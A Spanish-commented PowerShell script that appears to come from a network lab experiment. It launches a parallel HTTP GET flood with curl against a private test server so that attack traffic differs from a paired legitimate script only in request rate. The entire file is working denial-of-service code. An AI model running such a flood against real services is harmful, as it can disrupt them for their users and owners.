# 2b ATACANTE (inundacion con curl). El legitimo de 2b es legit_mix.ps1 en el otro nodo.
# Corre en el nodo ATACANTE de 2b, lanzado en el minuto 2:00 de la captura.
# N procesos en paralelo; cada uno hace un bucle SIN pausa: una invocacion de curl.exe por peticion GET
# (una conexion TCP por peticion, sin keep-alive), a una ruta AL AZAR de las MISMAS 7 que usa legit_mix.ps1.
# Asi ataque y legitimo piden las mismas paginas con la misma orden de curl y solo se diferencian en la TASA.
# La orden es la misma que la de legit_mix.ps1 (curl.exe -s -o NUL <url>): no se anade ninguna cabecera ni opcion
# que cambie la peticion. Unica diferencia: --max-time 10, que no cambia la peticion y evita que un proceso
# se quede colgado para siempre.
#
# Uso: powershell -ExecutionPolicy Bypass -File .\ataque2b_curl.ps1 -N <procesos> [-Segundos 480]
#   -N         numero de procesos curl en paralelo. POR DEFECTO EN BLANCO hasta la calibracion de 1 min
#              (objetivo ~100 peticiones/s; lanzar con -Segundos 60 y mirar la tasa que imprime). Anotar el N
#              elegido aqui y en la bitacora ANTES de la primera ejecucion. Sin -N, el script no arranca.
#   -Segundos  duracion hasta el deadline: 480 s (minuto 2 a minuto 10). Parada manual en el minuto 10: Ctrl+C
#              (en una parada manual no se imprime el total de peticiones).
#
# N de las ejecuciones 2b: 20. Fijado el 20/11 tras la calibracion y ANTES de la primera ejecucion; se registra
# en este fichero despues (la version que se ejecuto en las Windows, SHA-256 f1e0b782..., tenia aqui el valor en blanco).
param([int]$N, [int]$Segundos = 480, [string]$Base = "http://10.0.100.10")

if ($N -lt 1) {
    Write-Host "Falta -N (numero de procesos curl). Se fija tras la calibracion de 1 min; ver la cabecera."
    exit 1
}
$rutas = @("/", "/productos.html", "/contacto.html", "/documentos.html", "/datos.json", "/style.css", "/app.js")

$trabajador = {
    param($Base, $Rutas, $Fin)
    $hechas = 0
    while ((Get-Date) -lt $Fin) {
        $ruta = $Rutas[(Get-Random -Maximum $Rutas.Count)]
        curl.exe -s -o NUL --max-time 10 "$Base$ruta"
        $hechas++
    }
    $hechas
}

$t0 = Get-Date
$fin = $t0.AddSeconds($Segundos)
Write-Host "2b ATACANTE: $N procesos curl en paralelo contra $Base, 7 rutas al azar, sin pausa."
Write-Host "Inicio (hora de esta Windows): $($t0.ToString('HH:mm:ss')); deadline: $($fin.ToString('HH:mm:ss'))"
$trabajos = 1..$N | ForEach-Object { Start-Job -ScriptBlock $trabajador -ArgumentList $Base, $rutas, $fin }
try {
    Wait-Job $trabajos | Out-Null
    $total = 0
    foreach ($t in $trabajos) { $r = Receive-Job $t; if ($r) { $total += [int]$r } }
    $dur = ((Get-Date) - $t0).TotalSeconds
    Write-Host ("Fin: {0}. Peticiones: {1} en {2:N0} s = {3:N1} peticiones/s con N = {4}" -f (Get-Date).ToString('HH:mm:ss'), $total, $dur, ($total / $dur), $N)
} finally {
    $trabajos | Stop-Job -ErrorAction SilentlyContinue
    $trabajos | Remove-Job -Force -ErrorAction SilentlyContinue
}
